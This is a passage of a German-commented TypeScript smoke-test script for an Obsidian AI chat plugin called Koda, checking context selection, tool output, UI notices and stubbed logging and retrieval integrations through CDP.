          return { gekuerzt: gekuerzt.length, hatMeldung: /gek(ü|ue)rzt: \\d+ von \\d+ Zeichen|cut: \\d+ of \\d+ chars/.test(ctx.text), laenge: ctx.text.length };
        `,
        10_000,
      );
      if (r === null) throw new Error(`kein gekuerzter Eintrag bei Budget ${BUDGET34} — Gegenstand nicht beruehrt`);
      ok34 = r.hatMeldung && r.laenge <= 4000;
      detail34 = `Budget ${BUDGET34} · gekuerzte Eintraege ${r.gekuerzt} · Meldung im Block ${r.hatMeldung} · Blocklaenge ${r.laenge} Z.`;
    } catch (error) {
      detail34 = `Abbruch: ${errorMessage(error)}`;
    } finally {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.settings.contextBudgetChars = ${JSON.stringify(vorherBudget)};
        await p.saveSettings();
        return true;
      `).catch(() => undefined);
    }
    record("34. Die Budget-Kappung meldet sich im Block, statt still zu kuerzen", ok34, detail34);

    // ---- 35: Manuell hinzugefuegte Notiz geht mit und laesst sich wieder entfernen
    // Gegenprobe: in `src/vendor/kit-app/koda-agent/core/context/candidates.ts` die `manual`-Schleife
    // (`for (const p of input.manual) nimm(...)`) entfernen, neu bauen/deployen. Erwartung:
    // `mitManuell` enthaelt den Pfad nie, der Punkt wird rot.
    let ok35 = false;
    let detail35 = "";
    try {
      const r = await cdp.evaluate<{ ohne: string[]; mitManuell: string[]; danach: string[]; ziel: string }>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        const ZIEL = "Notes/Compaction.md";
        const ohne = ((await p.currentContext())?.items ?? []).map((i) => i.path);
        p.addContextPaths([ZIEL]);
        const mitManuell = ((await p.currentContext())?.items ?? []).filter((i) => i.source === "manual").map((i) => i.path);
        p.removeContextPath(ZIEL);
        const danach = ((await p.currentContext())?.items ?? []).filter((i) => i.source === "manual").map((i) => i.path);
        return { ohne, mitManuell, danach, ziel: ZIEL };
      `);
      ok35 = r.mitManuell.includes(r.ziel) && !r.danach.includes(r.ziel);
      detail35 = `manuell nach dem Hinzufuegen: [${r.mitManuell.join(", ")}] · nach dem Entfernen: [${r.danach.join(", ")}]`;
    } catch (error) {
      detail35 = `Abbruch: ${errorMessage(error)}`;
    } finally {
      // Modus und Auswahl zurueck auf den Stand vor Punkt 33 — 34/35 liefen absichtlich
      // beide im Modus Notiz weiter.
      await cdp.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.resetContextSelection();
        await app.commands.executeCommandById(${JSON.stringify(`${PLUGIN_ID}:context-mode-`)} + ${JSON.stringify(vorherMode33)});
        return true;
      `).catch(() => undefined);
    }
    record("35. Eine von Hand hinzugefuegte Notiz geht mit und laesst sich wieder entfernen", ok35, detail35);

    // ---- 36: read_note liest eine .base
    // Gegenprobe: in `src/vendor/kit-app/koda-agent/obsidian/vault-tools.ts` das zweite Argument von
    // `resolveNotePath(path, READ_EXTENSIONS)` in `read` entfernen, neu bauen/deployen.
    // Erwartung: `ok` ist false, die Fehlermeldung nennt `.md`, der Punkt wird rot.
    let ok36 = false;
    let detail36 = "";
    try {
      const r = await cdp.evaluate<{ ok: boolean; inhalt: string; mdOk: boolean }>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        const tools = p.buildTools();
        const aus = await tools.run("read_note", { path: "Notes/Overview.base" });
        const md = await tools.run("read_note", { path: "Notes/Tools.md" });
        return { ok: aus.ok === true, inhalt: (aus.content ?? aus.error ?? "").slice(0, 120), mdOk: md.ok === true };
      `);
      // Die .md-Probe daneben belegt, dass das Werkzeug ueberhaupt laeuft — sonst waere ein
      // rotes 36 auch mit einem kaputten read_note erklaerbar.
      ok36 = r.ok && r.inhalt.includes("views:") && r.mdOk;
      detail36 = `.base gelesen: ${r.ok} · .md gelesen: ${r.mdOk} · Anfang: ${JSON.stringify(r.inhalt.slice(0, 60))}`;
    } catch (error) {
      detail36 = `Abbruch: ${errorMessage(error)}`;
    }
    record("36. read_note liest eine .base aus dem Fixture (und weiterhin .md)", ok36, detail36);

    // ---- 37: Quellen-Chips unter der Antwort
    // Der Punkt setzt einen kuenstlichen Verlauf, weil der Smoke bewusst ohne Modell laeuft.
    // Gemessen wird der RENDERER, und der ist die einzige Stelle, an der aus dem
    // persistierten `context.items` sichtbare Chips werden.
    // Gegenprobe: in `src/vendor/kit-app/koda-agent/core/context/labels.ts` in `sourceChips` den `kind`-Filter
    // entfernen. Erwartung: der Zeiger-Eintrag erscheint als dritter Chip, `chips` ist 3
    // statt 2, der Punkt wird rot.
    let ok37 = false;
    let detail37 = "";
    try {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        window.__kodaLogVorher = p.chatLog;
        p.chatLog = [
          { role: "user", content: "Frage", context: { mode: "note", text: "Block", items: [
            { source: "active", path: "Notes/Project plan.md", kind: "full", chars: 500 },
            { source: "link", path: "Notes/Tools.md", kind: "full", chars: 200 },
            { source: "tab", path: "Notes/Compaction.md", kind: "pointer", chars: 11 },
          ] } },
          { role: "assistant", content: "Antwort" },
        ];
        for (const l of app.workspace.getLeavesOfType(${JSON.stringify(VIEW_TYPE)})) l.view.renderLog();
        return true;
      `);
      const r = await pollUntil<{ anzahl: number; titel: string[]; hoehe: number }>(
        cdp,
        `
          const leiste = document.querySelector(".koda-sources");
          if (!leiste) return null;
          const chips = Array.from(leiste.querySelectorAll(".koda-source-chip"));
          if (chips.length === 0) return null;
          return {
            anzahl: chips.length,
            titel: chips.map((c) => c.getAttribute("title")),
            hoehe: Math.min(...chips.map((c) => c.getBoundingClientRect().height)),
          };
        `,
        8_000,
      );
      if (r === null) throw new Error("keine Quellen-Leiste innerhalb 8s gerendert");
      ok37 = r.anzahl === 2 && r.hoehe > 0 && !r.titel.includes("Notes/Compaction.md");
      detail37 = `Chips ${r.anzahl} · kleinste Hoehe ${r.hoehe}px · Titel: ${r.titel.join(" | ")}`;
    } catch (error) {
      detail37 = `Abbruch: ${errorMessage(error)}`;
    } finally {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        if (window.__kodaLogVorher) { p.chatLog = window.__kodaLogVorher; delete window.__kodaLogVorher; }
        for (const l of app.workspace.getLeavesOfType(${JSON.stringify(VIEW_TYPE)})) l.view.renderLog();
        return true;
      `).catch(() => undefined);
    }
    record("37. Quellen-Chips stehen unter der Antwort — nur Volltext-Quellen, Hoehe > 0", ok37, detail37);

    // ---- 38: Kontext-Tab zeigt einen sichtbaren Fehlerzustand, wenn das ViewModel ablehnt
    // Zusatzpunkt (nicht im Plan) — Befund aus Task 8, Review 2026-09-05: `ContextPanel.render()`
    // faengt eine Ablehnung von `host.viewModel()` ab und malt einen Fehlerzustand
    // (§8-Vokabular: `is-error`, `alert-triangle`, sichtbarer Fliesstext). Kein Unit-Test
    // erreicht das, weil es an der Kante zum Host haengt (Promise-Rejection ueber den
    // View-Kanal). Gemessen wird der Zustand, nicht der Code: `contextViewModel` wird
    // durch eine ablehnende Fassung ersetzt, dann neu gerendert.
    // Gegenprobe: in `src/vendor/kit-app/koda-agent/obsidian/context-panel.ts` das `.catch(...)` an `render()`
    // entfernen. Erwartung: die Ablehnung landet unbehandelt (Konsole), `.koda-ctx-summary`
    // bekommt nie `is-error`, `pollUntil` laeuft in den Timeout, der Punkt wird rot.
    let ok38 = false;
    let detail38 = "";
    try {
      await cdp.evaluate(`
        await app.commands.executeCommandById(${JSON.stringify(`${PLUGIN_ID}:tab-context`)});
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        window.__koda38Original = p.contextViewModel.bind(p);
        p.contextViewModel = () => Promise.reject(new Error("smoke-38"));
        for (const l of app.workspace.getLeavesOfType(${JSON.stringify(VIEW_TYPE)})) l.view.syncContextPanel();
        return true;
      `);
      const r = await pollUntil<{ istFehler: boolean; bodyHoehe: number; bodyText: string }>(
        cdp,
        `
          const summary = document.querySelector(".koda-ctx-summary");
          if (!summary || !summary.classList.contains("is-error")) return null;
          const body = document.querySelector(".koda-ctx-body");
          const rect = body ? body.getBoundingClientRect() : null;
          const text = body ? body.textContent.trim() : "";
          if (!rect || text === "") return null;
          return { istFehler: true, bodyHoehe: rect.height, bodyText: text };
        `,
        8_000,
      );
      if (r === null) throw new Error("keine Fehlerdarstellung innerhalb 8s");
      ok38 = r.istFehler && r.bodyHoehe > 0 && r.bodyText.length > 0;
      detail38 = `is-error: ${r.istFehler} · Body-Hoehe ${r.bodyHoehe}px · Text: "${r.bodyText}"`;
    } catch (error) {
      detail38 = `Abbruch: ${errorMessage(error)}`;
    } finally {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        if (window.__koda38Original) { p.contextViewModel = window.__koda38Original; delete window.__koda38Original; }
        for (const l of app.workspace.getLeavesOfType(${JSON.stringify(VIEW_TYPE)})) l.view.syncContextPanel();
        return true;
      `).catch(() => undefined);
    }
    record("38. Kontext-Tab zeigt einen sichtbaren Fehlerzustand, wenn das ViewModel ablehnt", ok38, detail38);

    // ---- 39: Knopf und Befehl "+ Aktive Notiz" landen auf demselben Zustand
    // Zusatzpunkt (nicht im Plan) — Befund aus Task 8, Review 2026-09-05 (Befund 6): der
    // Knopf im Kontext-Tab rief vorher seine eigene Kopie der Orchestrierung, statt
    // `addContextActive()` zu teilen. Gemessen wird auf dem ZUSTAND (`contextManual`), nicht
    // am Code: Befehl ausloesen, Zustand lesen, zuruecksetzen, Knopf klicken, Zustand
    // erneut lesen — beide muessen denselben Pfad eintragen.
    // ⚠️ Ehrlicher Grenzfall: der Punkt bleibt nur so lange gruen, wie Knopf und Befehl
    // ZUFAELLIG dasselbe Ergebnis liefern. Eine Gegenprobe, die den Knopf auf einen von
    // Hand nachgebauten Duplikat-Pfad umstellt (statt `this.host.addActive()` zu rufen),
    // waere semantisch derselbe Fehler wie der behobene Befund — trifft aber nur dann auf
    // einen roten Punkt, wenn der Duplikat-Nachbau tatsaechlich abweicht. `-notiz`/`-ordner`
    // oeffnen je ein Modal und sind fuer einen automatisierten Klick nicht geeignet; nur die
    // aktive-Notiz-Variante ist ohne Modal pruefbar.
    // Gegenprobe: in `src/vendor/kit-app/koda-agent/obsidian/context-panel.ts` den "+ Aktive Notiz"-Knopf auf
    // `this.host.addActive()` durch einen eigenen Aufbau ersetzen, der einen ANDEREN Pfad
    // eintraegt (z. B. fest "Notes/Tools.md" statt der aktiven Notiz). Erwartung:
    // `nachKlick` enthaelt "Notes/Tools.md" statt des Pfads der aktiven Notiz, `ok39` wird
    // false, der Punkt rot.
    let ok39 = false;
    let detail39 = "";
    try {
      const start = await cdp.evaluate<{ idx: number; aktivPfad: string | null; nachBefehl: string[] }>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        ${SCENE_JS}
        p.resetContextSelection();
        await app.commands.executeCommandById(${JSON.stringify(`${PLUGIN_ID}:context-add-active`)});
        return { idx, aktivPfad: app.workspace.activeLeaf?.view?.file?.path ?? null, nachBefehl: [...p.contextManual] };
      `);
      if (start.idx < 0) throw new Error(start.idx === -2 ? "Fixture-Notiz Notes/Project plan.md fehlt" : "Kulisse nicht hergestellt");
      if (start.aktivPfad === null) throw new Error("keine aktive Notiz nach der Kulisse");
      await cdp.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.resetContextSelection();
        await app.commands.executeCommandById(${JSON.stringify(`${PLUGIN_ID}:tab-context`)});
        return true;
      `);
      const sichtbar = await pollUntil<boolean>(cdp, `return !!document.querySelector(".koda-ctx-add button") || null;`, 8_000);
      if (sichtbar !== true) throw new Error("Kontext-Tab-Knoepfe nicht innerhalb 8s sichtbar");
      const geklickt = await clickReal(cdp, `document.querySelector(".koda-ctx-add button:first-of-type")`);
      if (!geklickt) throw new Error("Knopf '+ Aktive Notiz' nicht klickbar");
      const nachKlick = await pollUntil<string[]>(
        cdp,
        `
          const m = [...app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].contextManual];
          return m.length > 0 ? m : null;
        `,
        8_000,
      );
      if (nachKlick === null) throw new Error("kein manueller Eintrag nach dem Klick innerhalb 8s");
      ok39 = start.nachBefehl.includes(start.aktivPfad) && nachKlick.includes(start.aktivPfad);
      detail39 = `aktive Notiz: ${start.aktivPfad} · nach Befehl: [${start.nachBefehl.join(", ")}] · nach Klick: [${nachKlick.join(", ")}]`;
    } catch (error) {
      detail39 = `Abbruch: ${errorMessage(error)}`;
    } finally {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.resetContextSelection();
        await app.commands.executeCommandById(${JSON.stringify(`${PLUGIN_ID}:tab-chat`)});
        return true;
      `).catch(() => undefined);
    }
    record("39. Knopf '+ Aktive Notiz' und Befehl context-add-active landen auf demselben Zustand", ok39, detail39);

    // --- 40. Abgeschnittene Antwort (finish_reason "length", MIT Text) wird als Hinweis
    // gemeldet, nicht verschluckt ---------------------------------------------
    // Die pure Auswertung ist laengst durch Unit-Tests belegt (chat_client.test.ts,
    // loop.test.ts). Was die dort NICHT sehen koennen, ist die Obsidian-Kante: main.ts
    // setzt lastNotice, view.ts rendert ihn. Ein echter finish_reason:"length"-Chunk aus
    // einem eigenen SSE-Server (wie Pruefpunkt 3-5, kein Modell noetig) ist dafuer das
    // richtige Mittel — direktes chatLog-Pushen (Muster Pruefpunkt 6/7) wuerde main.ts'
    // Event-Handler gar nicht durchlaufen und den Punkt seines Gegenstands berauben.
    await fake?.close();
    const truncStub = { content: "Halber Satz", finishReason: "length" };
    fake = await startFakeEndpoint(0, truncStub);
    let detail40 = "";
    let ok40 = false;
    try {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.settings.endpoints = [{ url: ${JSON.stringify(fake.url)} }];
        await p.saveSettings();
        await p.newChat();
        void p.ask("Smoke-Test: bitte antworten.");
        return true;
      `);
      const getroffen = await pollUntil<{ noticeText: string; noticeKlasse: string; assistantText: string; busy: boolean }>(
        cdp,
        `
          const p2 = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          if (p2.busy) return null;
          const el = app.workspace.getLeavesOfType(${JSON.stringify(VIEW_TYPE)})[0]?.view?.containerEl;
          // Nicht die erste Notiz nehmen: das Fixture hat einen aktiven Skill, und dessen
          // ".koda-notice.koda-skills" steht laut renderLog() VOR dem Verlauf, waehrend
          // lastNotice zuletzt gerendert wird — ein blosses ".koda-notice" hier waere ein
          // Falsch-Gruen auf den Skill-Hinweis, nicht auf den Trunkierungs-Hinweis.
          const notice = el?.querySelector(".koda-notice:not(.koda-skills):not(.koda-sources)");
          const assistant = el?.querySelector(".koda-assistant:not(.koda-placeholder)");
          if (!notice || !assistant) return null;
          return {
            noticeText: notice.textContent.trim(),
            noticeKlasse: notice.className,
            assistantText: assistant.textContent.trim(),
            busy: p2.busy,
          };
        `,
        15_000,
      );
      ok40 =
        getroffen !== null
        && getroffen.busy === false
        && !getroffen.noticeKlasse.includes("koda-error")
        && getroffen.assistantText.includes(truncStub.content)
        && getroffen.noticeText.length > 0;
      detail40 = getroffen
        ? `Notiz „${getroffen.noticeText.slice(0, 90)}“ (${getroffen.noticeKlasse}) · Antworttext „${getroffen.assistantText}“`
        : "kein Hinweis und keine Antwortblase innerhalb 15s";
      if (ok40) {
        mkdirSync("/tmp/w6-shots", { recursive: true });
        const box = await boxOf(cdp, ".koda-log");
        const png = await capture(cdp, box ?? undefined);
        writeFileSync("/tmp/w6-shots/koda-truncated.png", png);
      }
    } catch (error) {
      detail40 = `Abbruch: ${errorMessage(error)}`;
    } finally {
      await fake?.close();
      fake = null;
    }
    record("40. Abgeschnittene Antwort (finish_reason length, mit Text) meldet einen Hinweis statt zu schweigen", ok40, detail40);

    // --- 41. llm-lab-Meldestrecke (Konsumenten-Seite) -----------------------
    // Spiegelbild zu Punkt 40: kein Modell noetig, echter p.ask()-Roundtrip gegen den
    // gleichen SSE-Stub-Server (Muster oben), diesmal mit finish_reason "stop". Geprueft
    // wird NICHT, ob ein echtes llm-lab die Zeile speichert (das ist dessen Smoke) — nur,
    // dass Koda ueberhaupt meldet und mit welchen Feldern (Task „llm-lab als Konsument
    // anschliessen", apiVersion 4: turnId, promptTemplate, contextPaths).
    //
    // Ein Stub statt eines echten Lab, aus demselben Grund wie in vault-rags Treiber: die
    // Zusage ist "wir rufen logToLab(app, {...}) mit diesen Feldern", nicht "das Lab
    // verhaelt sich richtig" — und ein echtes Lab im Fixture wuerde dessen Aufzeichnung mit
    // Testzeilen verunreinigen. Das Fixture fuehrt llm-lab nicht (community-plugins.json),
    // der Zweig laeuft hier also immer; ein spaeter installiertes echtes Lab wird trotzdem
    // erkannt und der Punkt uebersprungen statt es zu verunreinigen.
    const labVorher = await cdp.evaluate<boolean>(`return !!app.plugins.plugins["llm-lab"];`);
    let detail41 = "";
    let ok41 = false;
    if (labVorher) {
      detail41 = "uebersprungen — ein llm-lab-Eintrag existiert bereits (echtes Plugin oder Rest eines abgebrochenen Laufs); Stub wuerde ihn ueberschreiben";
      record("41. llm-lab-Meldestrecke (Konsumenten-Seite): turnId/promptTemplate/Nachrichten korrekt gemeldet", true, detail41);
    } else {
      fake = await startFakeEndpoint(0, { content: "Ok.", finishReason: "stop" });
      try {
        await cdp.evaluate(`
          window.__kodaLabSeen = [];
          app.plugins.plugins["llm-lab"] = {
            __kodaSmokeStub: true,
            api: {
              apiVersion: 4,
              status: () => ({ apiVersion: 4, recording: true }),
              log: (input) => { window.__kodaLabSeen.push(input); return "smoke-" + window.__kodaLabSeen.length; },
            },
          };
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          p.settings.endpoints = [{ url: ${JSON.stringify(fake.url)} }];
          await p.saveSettings();
          await p.newChat();
          void p.ask("Smoke-Test: bitte antworten.");
          return true;
        `);
        const gemeldet = await pollUntil<{
          feature: string; model: string; endpointUrl: string; content: string;
          latencyMs: number; turnId: string; promptTemplate: string;
          messages: { role: string; content: string }[];
        }>(
          cdp,
          `
            const p2 = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
            if (p2.busy) return null;
            const seen = window.__kodaLabSeen || [];
            return seen.length > 0 ? seen[0] : null;
          `,
          15_000,
        );
        ok41 =
          gemeldet !== null
          && gemeldet.feature !== ""
          && gemeldet.endpointUrl === fake.url
          && gemeldet.content === "Ok."
          && gemeldet.latencyMs >= 0
          && typeof gemeldet.turnId === "string" && gemeldet.turnId !== ""
          && gemeldet.promptTemplate !== ""
          && Array.isArray(gemeldet.messages)
          && gemeldet.messages.some((m) => m.role === "user" && m.content.includes("Smoke-Test"))
          && !gemeldet.messages.some((m) => (m as { role: string }).role === "tool");
        detail41 = gemeldet
          ? `feature „${gemeldet.feature}“ · model „${gemeldet.model}“ · turnId ${gemeldet.turnId.slice(0, 12)}… · `
            + `promptTemplate ${gemeldet.promptTemplate.length} Z. · Nachrichten ${gemeldet.messages.length} (nur system/user/assistant) · content „${gemeldet.content}“`
          : "kein log()-Aufruf innerhalb 15s";
      } catch (error) {
        detail41 = `Abbruch: ${errorMessage(error)}`;
      } finally {
        await fake?.close();
        fake = null;
        await cdp.evaluate(`
          delete app.plugins.plugins["llm-lab"];
          delete window.__kodaLabSeen;
          return true;
        `).catch(() => undefined);
      }
      record("41. llm-lab-Meldestrecke (Konsumenten-Seite): turnId/promptTemplate/Nachrichten korrekt gemeldet", ok41, detail41);
    }

    // --- 42. list_notes nennt Unterordner — auch einen ohne Notiz -----------------
    // Anlass 2026-09-25: `list_notes("_Koda")` meldete „4 von 4 Notizen", verschwieg drei
    // bewohnte Unterordner, und Koda berichtete sie als nicht existent. Die pure Schicht ist
    // unit-getestet; offen ist hier nur die NAHT: liefert `vault.getAllFolders()` einen Ordner
    // ohne Notiz wirklich, und taucht die Wurzel ("/") nirgends als Unterordner auf?
    // Der Punkt baut seinen Zustand selbst und prueft vorher, dass es ihn noch nicht gibt
    // (CORE-TEST-21) — sonst misst ein Rest aus einem abgebrochenen Lauf statt des Prueflings.
    const W42 = "Koda/smoke42";
    let detail42 = "nicht gelaufen";
    let ok42 = false;
    let eigen42 = true; // aufgeraeumt wird nur, was dieser Lauf angelegt hat
    try {
      const r42 = await cdp.evaluate<{
        vorher: boolean;
        flat?: { ok: boolean; content?: string; error?: string };
        root?: { ok: boolean; content?: string; error?: string };
        fehlt?: { ok: boolean; content?: string; error?: string };
      }>(`
        const W = ${JSON.stringify(W42)};
        if (app.vault.getAbstractFileByPath(W) !== null) return { vorher: true };
        await app.vault.createFolder(W + "/Voll");
        await app.vault.createFolder(W + "/Ohne");
        await app.vault.create(W + "/Voll/a.md", "x");
        await app.vault.create(W + "/oben.md", "x");
        const t = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].buildTools();
        return {
          vorher: false,
          flat: await t.run("list_notes", { folder: W }),
          root: await t.run("list_notes", { folder: "" }),
          fehlt: await t.run("list_notes", { folder: W + "/Gibtsnicht" }),
        };
      `);
      eigen42 = !r42.vorher;
      if (r42.vorher) {
        detail42 = `${W42} existiert schon (Rest eines abgebrochenen Laufs?) — nicht gemessen, bitte von Hand entfernen`;
      } else {
        const flat = r42.flat?.content ?? r42.flat?.error ?? "";
        const root = r42.root?.content ?? r42.root?.error ?? "";
        const ohne = flat.includes(`${W42}/Ohne (keine Notiz)`);
        const voll = flat.includes(`${W42}/Voll (1 Notiz)`);
        const kopf = /2 Unterordner/.test(flat.split("\n")[0] ?? "");
        // Die Wurzel-Liste muss Unterordner nennen (das Fixture hat welche), und keiner davon
        // darf die Wurzel selbst sein — Obsidian fuehrt sie als "/", ein Filterfehler zeigte
        // sie als "/ (…)" oder als leeren Namen " (…)".
        const wurzelZeile = root.split("\n")[1] ?? "";
        const wurzelSauber = wurzelZeile.startsWith("Unterordner: ")
          && wurzelZeile.slice("Unterordner: ".length).split(" · ").every((e) => !e.startsWith("/") && !e.startsWith("("));
        const fehlt = r42.fehlt?.ok === false && /gibt es nicht/.test(r42.fehlt.error ?? "");
        ok42 = r42.flat?.ok === true && ohne && voll && kopf && wurzelSauber && fehlt;
        const zweite = flat.split("\n")[1] ?? "";
        detail42 = `Kopf ${kopf ? "nennt 2 Unterordner" : "OHNE Unterordnerzahl"} · „${zweite.slice(0, 90)}“ · `
          + `Ohne ${ohne ? "gesehen" : "FEHLT"} · Voll ${voll ? "gesehen" : "FEHLT"} · Wurzel ${wurzelSauber ? "sauber" : "MIT „/“"} · `
          + `fehlender Ordner ${fehlt ? "als nicht existent gemeldet" : `NICHT: ${(r42.fehlt?.error ?? r42.fehlt?.content ?? "").slice(0, 60)}`}`;
      }
    } catch (error) {
      detail42 = `Abbruch: ${errorMessage(error)}`;
    } finally {
      if (eigen42) await cdp.evaluate(`
        const f = app.vault.getAbstractFileByPath(${JSON.stringify(W42)});
        if (f) await app.vault.delete(f, true);
        return true;
      `).catch(() => undefined);
    }
    record("42. list_notes nennt Unterordner, auch einen ohne Notiz; fehlender Ordner als nicht existent", ok42, detail42);

    // ── 43–46: Etappe 3a — vault-rag als Quelle (Stub, Muster Punkt 41) ─────────────────
    // Der Stub erfuellt `readRetrievalApi` (apiVersion 1, status/search/related als Funktionen)
    // und protokolliert jede Anfrage in window.__kodaRagSeen. `window.__kodaRagFail` schaltet
    // search() auf { ok:false, reason:"offline" } — die Gegenprobe fuer den Hinweis im Block.
    const ragVorher = await cdp.evaluate<boolean>(`return !!app.plugins.plugins["vault-retrieval"];`);
    const installRagStub = (): Promise<unknown> => cdp.evaluate(`
      window.__kodaRagSeen = [];
      window.__kodaRagFail = false;
      app.plugins.plugins["vault-retrieval"] = {
        __kodaSmokeStub: true,
        api: {
          apiVersion: 1,
          status: () => ({ apiVersion: 1, indexed: true, noteCount: 4, reindexing: false }),
          search: async (q, o) => {
            window.__kodaRagSeen.push({ op: "search", q, k: o && o.k });
            return window.__kodaRagFail
              ? { ok: false, reason: "offline" }
              : { ok: true, hits: [{ path: "Notes/Compaction.md", score: 0.9 }] };
          },
          related: async (p, o) => {
            window.__kodaRagSeen.push({ op: "related", p, k: o && o.k });
            return { ok: true, hits: [{ path: "Koda/Memory.md", score: 0.8 }] };
          },
        },
      };
      return true;
    `);
    const removeRagStub = (): Promise<unknown> => cdp.evaluate(`
      if (app.plugins.plugins["vault-retrieval"]?.__kodaSmokeStub) delete app.plugins.plugins["vault-retrieval"];
      delete window.__kodaRagSeen; delete window.__kodaRagFail;
      return true;
    `).catch(() => undefined);

    if (ragVorher) {
      const grund = "uebersprungen — ein vault-retrieval-Eintrag existiert bereits (echtes Plugin oder Rest eines abgebrochenen Laufs); Stub wuerde ihn ueberschreiben";
      record("43. Modus Vault: Treffer zur gesendeten Frage im Volltext, Fehlschlag meldet sich", true, grund);
      record("44. Modus Vault ist ohne vault-rag gesperrt (Dropdown und Befehl)", true, grund);
      record("45. Modus Notiz: semantische Nachbarn aus related(), K = 0 schaltet ab", true, grund);
      record("46. Kontext-Tab: Vault-Vorschau folgt dem Entwurf im Eingabefeld (entprellt)", true, grund);
    } else {
      // ── 43 ──
      let ok43 = false; let detail43 = "";
      try {
        await installRagStub();
        const r = await cdp.evaluate<{ mode: string; items: string[]; seen: { op: string; q: string; k: number }[]; k: number; failText: string; failItems: string[] }>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          p.setContextMode("vault");
          const frage = "Wie funktioniert die Verdichtung?";
          const ctx = await p.currentContext(frage);
          window.__kodaRagFail = true;
          const fail = await p.currentContext(frage);
          return {
            mode: ctx?.mode ?? "",
            items: (ctx?.items ?? []).map((i) => i.source + ":" + i.path + ":" + i.kind),
            seen: window.__kodaRagSeen,
            k: p.settings.contextAutoK,
            failText: fail?.text ?? "",
            failItems: (fail?.items ?? []).map((i) => i.source + ":" + i.path),
          };
        `);
        const suche = r.seen.find((s) => s.op === "search");
        ok43 = r.mode === "vault"
          && r.items.includes("vault:Notes/Compaction.md:full")
          && suche?.q === "Wie funktioniert die Verdichtung?" && suche.k === r.k
          && /Vault-Suche nicht verfügbar|Vault search unavailable/.test(r.failText)
          && !r.failItems.some((i) => i.startsWith("vault:"));
        detail43 = `Modus ${r.mode} · Eintraege ${r.items.join(", ")} · Suche „${suche?.q ?? "—"}" k=${String(suche?.k)} · Gegenprobe offline: ${/nicht verfügbar|unavailable/.test(r.failText) ? "Hinweis im Block" : "KEIN Hinweis"}`;
      } catch (error) {
        detail43 = `Abbruch: ${errorMessage(error)}`;
      }
      record("43. Modus Vault: Treffer zur gesendeten Frage im Volltext, Fehlschlag meldet sich", ok43, detail43);

      // ── 44 ── (Stub steht noch: erst MIT, dann OHNE vault-rag messen)
      let ok44 = false; let detail44 = "";
      try {
        const mit = await cdp.evaluate<boolean>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          for (const v of app.workspace.getLeavesOfType(${JSON.stringify(VIEW_TYPE)})) v.view.syncContextMode();
          const opt = document.querySelector('.koda-input-bar select.koda-mode option[value="vault"]');
          return opt !== null && opt.disabled === false;
        `);
        await removeRagStub();
        const ohne = await cdp.evaluate<{ disabled: boolean; label: string; modeNachBefehl: string }>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          p.setContextMode("workspace");
          p.setContextMode("vault");
          const opt = document.querySelector('.koda-input-bar select.koda-mode option[value="vault"]');
          return { disabled: opt?.disabled === true, label: opt?.textContent ?? "", modeNachBefehl: p.contextMode };
        `);
        ok44 = mit && ohne.disabled && ohne.modeNachBefehl === "workspace" && /vault-rag/.test(ohne.label);
        detail44 = `mit Stub waehlbar: ${String(mit)} · ohne: gesperrt ${String(ohne.disabled)} („${ohne.label}"), Befehl laesst Modus auf „${ohne.modeNachBefehl}"`;
      } catch (error) {
        detail44 = `Abbruch: ${errorMessage(error)}`;
      }
      record("44. Modus Vault ist ohne vault-rag gesperrt (Dropdown und Befehl)", ok44, detail44);

      // ── 45 ──
      let ok45 = false; let detail45 = "";
      try {
        await installRagStub();
        const r = await cdp.evaluate<{ mit: string[]; ohne: string[]; seenRelated: boolean }>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          const file = app.vault.getFileByPath("Notes/Project plan.md");
          await app.workspace.getLeaf(false).openFile(file);
          p.setContextMode("note");
          const kVorher = p.settings.contextAutoK;
          const mit = await p.currentContext();
          p.settings.contextAutoK = 0;
          const ohne = await p.currentContext();
          p.settings.contextAutoK = kVorher;
          return {
            mit: (mit?.items ?? []).map((i) => i.source + ":" + i.path),
            ohne: (ohne?.items ?? []).map((i) => i.source + ":" + i.path),
            seenRelated: window.__kodaRagSeen.some((s) => s.op === "related" && s.p === "Notes/Project plan.md"),
          };
        `);
        ok45 = r.seenRelated && r.mit.includes("related:Koda/Memory.md") && !r.ohne.some((i) => i.startsWith("related:"));
        detail45 = `related() fuer die aktive Notiz: ${String(r.seenRelated)} · mit K: ${r.mit.join(", ")} · K=0: ${r.ohne.join(", ")}`;
      } catch (error) {
        detail45 = `Abbruch: ${errorMessage(error)}`;
      }
      record("45. Modus Notiz: semantische Nachbarn aus related(), K = 0 schaltet ab", ok45, detail45);

      // ── 46 ──
      let ok46 = false; let detail46 = "";
      try {
        await cdp.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          p.setContextMode("vault");
          window.__kodaRagSeen = [];
          const view = app.workspace.getLeavesOfType(${JSON.stringify(VIEW_TYPE)})[0].view;
          view.setTab("context");
          const input = view.containerEl.querySelector("textarea.koda-input");
          input.value = "Welche Werkzeuge hat Koda?";
          input.dispatchEvent(new Event("input"));
          return true;
        `);
